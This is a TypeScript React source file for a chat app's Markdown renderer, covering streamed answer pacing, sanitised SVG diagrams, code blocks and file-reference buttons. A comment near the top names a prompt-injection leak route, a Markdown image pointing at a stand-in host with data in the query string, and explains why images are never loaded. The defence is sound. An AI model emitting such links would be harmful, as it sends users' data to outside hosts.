import { isValidElement, type ReactNode, useEffect, useLayoutEffect, useMemo, useRef, useState } from "react";
import Markdown, { type Components } from "react-markdown";
import remarkGfm from "remark-gfm";
import DOMPurify from "dompurify";
import remarkMath from "remark-math";
import rehypeKatex from "rehype-katex";
import "katex/dist/katex.min.css";
import { ext, kindOf } from "./fileKind";
import { fileIcon } from "./icons";
import { CopyButton, ImageStrip, PicsCtx, type Pic } from "./ui";

function CodeBlock({ children }: { children?: ReactNode }) {
  const pre = useRef<HTMLPreElement>(null);
  return (
    <div className="code-block">
      <pre ref={pre}>{children}</pre>
      <CopyButton text={() => pre.current?.textContent ?? ""} label="Copy code" className="icon-btn code-copy" />
    </div>
  );
}

// Images are never loaded: a prompt-injected model could leak data via ![](https://evil/?d=...). javascript: URLs are
// dropped by react-markdown's default urlTransform.
const mdComponents: Components = {
  img: ({ src, alt }) => <a href={typeof src === "string" ? src : undefined} target="_blank" rel="noopener noreferrer">[image: {alt}] {src}</a>,
  a: ({ href, children }) => <a href={href} target="_blank" rel="noopener noreferrer">{children}</a>,
  pre: ({ children }) => {
    const code = isValidElement<{ className?: string; children?: ReactNode }>(children) ? children.props : undefined;
    return code?.className === "language-images" ? <ImageStrip text={String(code.children ?? "")} />
      : code?.className === "language-svg" ? <SvgBlock text={String(code.children ?? "")}>{children}</SvgBlock>
      : <CodeBlock>{children}</CodeBlock>;
  },
};

/** An answer's ```svg block drawn as a picture (diagrams). Scripts, event handlers and outside links are stripped,
 * so it can't run code or load anything (a leak path). While still being written it is drawn up to the last whole
 * tag (the parser closes what is still open), so each box shows as soon as it is written. */
function SvgBlock({ text, children }: { text: string; children: ReactNode }) {
  const svg = useMemo(() => {
    const upTo = text.slice(0, text.lastIndexOf(">") + 1);
    if (!/^\s*<svg[\s>]/.test(upTo)) return null;
    const clean = DOMPurify.sanitize(upTo, { USE_PROFILES: { svg: true, svgFilters: true }, FORBID_TAGS: ["image", "use", "foreignObject"] });
    return /^\s*<svg/.test(clean) ? clean : null;
  }, [text]);
  const box = useRef<HTMLDivElement>(null);
  useLayoutEffect(() => {
    if (!svg || !box.current) return;
    const next = new DOMParser().parseFromString(`<div>${svg}</div>`, "text/html").body.firstElementChild!;
    syncDom(box.current, next, box.current.childNodes.length > 0);
  }, [svg]);
  if (svg) return <div className="svg-block" ref={box} />;
  return /^\s*<?s?v?g?$|^\s*<svg/.test(text) ? <div className="svg-block" /> : <CodeBlock>{children}</CodeBlock>;
}

/** Makes cur's children match next's, keeping the nodes already there (so what's drawn stays put) and adding only
 * the new ones, which fade in (fade: not on the first draw, e.g. a reopened chat). */
function syncDom(cur: Element, next: Element, fade: boolean) {
  const a = cur.childNodes, b = next.childNodes;
  for (let i = 0; i < b.length; i++) {
    const n = b[i], c = a[i];
    if (c && c.nodeName === n.nodeName) {
      if (n instanceof Element && c instanceof Element) {
        for (const at of [...n.attributes]) if (c.getAttribute(at.name) !== at.value) c.setAttribute(at.name, at.value);
        syncDom(c, n, fade);
      } else if (c.nodeValue !== n.nodeValue) c.nodeValue = n.nodeValue;
      continue;
    }
    while (a.length > i) cur.removeChild(a[i]);
    const add = n.cloneNode(true);
    if (fade && add instanceof Element && cur.nodeName !== "DIV") add.classList.add("svg-in");
    cur.appendChild(add);
  }
  while (a.length > b.length) cur.removeChild(a[b.length]);
}

/** How far each answer has been shown while being written (msg_id -> chars), so when the finished answer replaces
 * the live one it goes on from there instead of showing the rest at once. */
export const smoothShown = new Map<string, number>();
/** When each answer's view went away (msg_id -> ms). Back after a moment (another session or page was open) the user
 * did not watch it being written, so it shows everything at once; right away (live answer swapped for the finished
 * one) it goes on at pace. */
const smoothLeft = new Map<string, number>();
function startPos(id: string, len: number): number {
  const left = smoothLeft.get(id), pos = smoothShown.get(id) ?? 0;
  smoothLeft.delete(id);
  return left !== undefined && performance.now() - left > 300 ? Math.max(pos, len) : pos;
}
const MAX_PACE = 180;  // chars/s an answer is let out at most (about 3 a frame): faster reads as a flood

/** Inside a ```svg block at pos: where it ends (or all that has arrived). Drawing isn't reading, so a diagram is
 * not paced like text: it goes out as fast as it arrives. Otherwise 0. */
function svgEnd(text: string, pos: number): number {
  const open = text.lastIndexOf("```svg", pos);
  if (open < 0 || text.lastIndexOf("```", pos - 1) > open) return 0;
  const close = text.indexOf("```", open + 6);
  return close < 0 ? text.length : close + 3;
}

export function SmoothMd({ id, text, done = false, images, onFile }: { id: string; text: string; done?: boolean; images?: Record<string, Pic[]>; onFile?: (path: string) => void }) {
  const [shown, setShown] = useState(() => startPos(id, text.length));
  const shownRef = useRef(shown);
  const live = useRef({ text, done, rate: 120, at: performance.now(), len: text.length });
  const r = live.current;
  if (text.length > r.len) {  // a chunk arrived: update the arrival speed (chars/s, smoothed)
    const now = performance.now(), dt = Math.max(0.05, (now - r.at) / 1000);
    r.rate = Math.min(2000, Math.max(30, 0.7 * r.rate + 0.3 * ((text.length - r.len) / dt)));
    r.at = now; r.len = text.length;
  }
  r.text = text; r.done = done;
  useEffect(() => {
    let raf = 0, prev = performance.now(), pos = shownRef.current;
    const tick = (now: number) => {
      const dt = Math.min(0.1, (now - prev) / 1000), c = live.current, goal = c.text.length, left = goal - pos;
      prev = now;
      if (left > 0) {
        const base = Math.min(c.rate, MAX_PACE);
        const speed = c.done ? Math.max(base, Math.min(MAX_PACE * 2, left / 2.5))
          : Math.min(MAX_PACE * 1.2, base * Math.min(3, Math.max(0.4, left / (base * 0.6))));
        pos = Math.min(goal, pos + Math.max(0.5, speed * dt));
        pos = Math.max(pos, svgEnd(c.text, Math.floor(pos)));
        smoothShown.set(id, pos);
        setShown(Math.floor(pos));
      } else if (c.done) {
        smoothShown.delete(id);
        return;
      }
      raf = requestAnimationFrame(tick);
    };
    raf = requestAnimationFrame(tick);
    // a hidden tab gets no frames, so the reveal would stall until the user came back: nobody watched it, so on
    // return show everything that arrived meanwhile at once
    const onVis = () => {
      if (document.hidden) return;
      pos = Math.max(pos, live.current.text.length);
      smoothShown.set(id, pos);
      setShown(Math.floor(pos));
      prev = performance.now();
    };
    document.addEventListener("visibilitychange", onVis);
    return () => {
      cancelAnimationFrame(raf); document.removeEventListener("visibilitychange", onVis);
      if (smoothShown.has(id)) smoothLeft.set(id, performance.now());
    };
  }, [id]);
  return <Md text={done && shown >= text.length ? text : text.slice(0, shown)} images={images} onFile={done ? onFile : undefined} />;
}

const OTHER_FILES = new Set(["pptx", "ppt", "doc", "xls", "zip", "odt", "ods", "mp3", "mp4", "wav"]);
/** `report.docx` or `/work/a/b.py` in an answer: a workspace file name (one line, has an extension) */
export const fileRef = (t: string) => {
  const p = t.trim().replace(/^\/work\//, "");
  const known = kindOf(p) !== "info" || OTHER_FILES.has(ext(p));  // `os.path`, `np.array` are code, not files
  return known && /^[^\s/][^\n<>|*?"]*\.[A-Za-z][A-Za-z0-9]{0,4}$/.test(p) && !/^[a-z]+:\/\//i.test(p) && !p.split("/").includes("..") ? p : undefined;
};
// "$70 … $128.69" is money, not inline math: escape a $ that comes right before a digit (code spans and fences untouched).
// $x^2$ and $$…$$ still render as math.
export function escapeCurrency(md: string): string {
  return md.split(/(```[\s\S]*?(?:```|$)|`[^`\n]*`)/).map((part, i) => i % 2 ? part : part.replace(/(^|[^\\$])\$(?=\d)/g, "$1\\$")).join("");
}

export const Md = ({ text, onFile, images }: { text: string; onFile?: (path: string) => void; images?: Record<string, Pic[]> }) => {
  // with onFile, inline code that names a file becomes a button that opens the preview (a missing file says so there)
  const components = useMemo<Components>(() => !onFile ? mdComponents : {
    ...mdComponents,
    code: ({ className, children }) => {
      const t = String(children), p = !className && !t.includes("\n") ? fileRef(t) : undefined;
      return p ? <button className="file-ref" onClick={() => onFile(p)} title={`Preview ${p}`}>{(() => { const I = fileIcon(p, kindOf(p)); return <I size={14} />; })()}<span>{children}</span></button>
        : <code className={className}>{children}</code>;
    },
  }, [onFile]);
  return <PicsCtx.Provider value={images}><div className="md"><Markdown remarkPlugins={[remarkGfm, remarkMath]} rehypePlugins={[[rehypeKatex, { throwOnError: false }]]} components={components}>{escapeCurrency(text)}</Markdown></div></PicsCtx.Provider>;
};
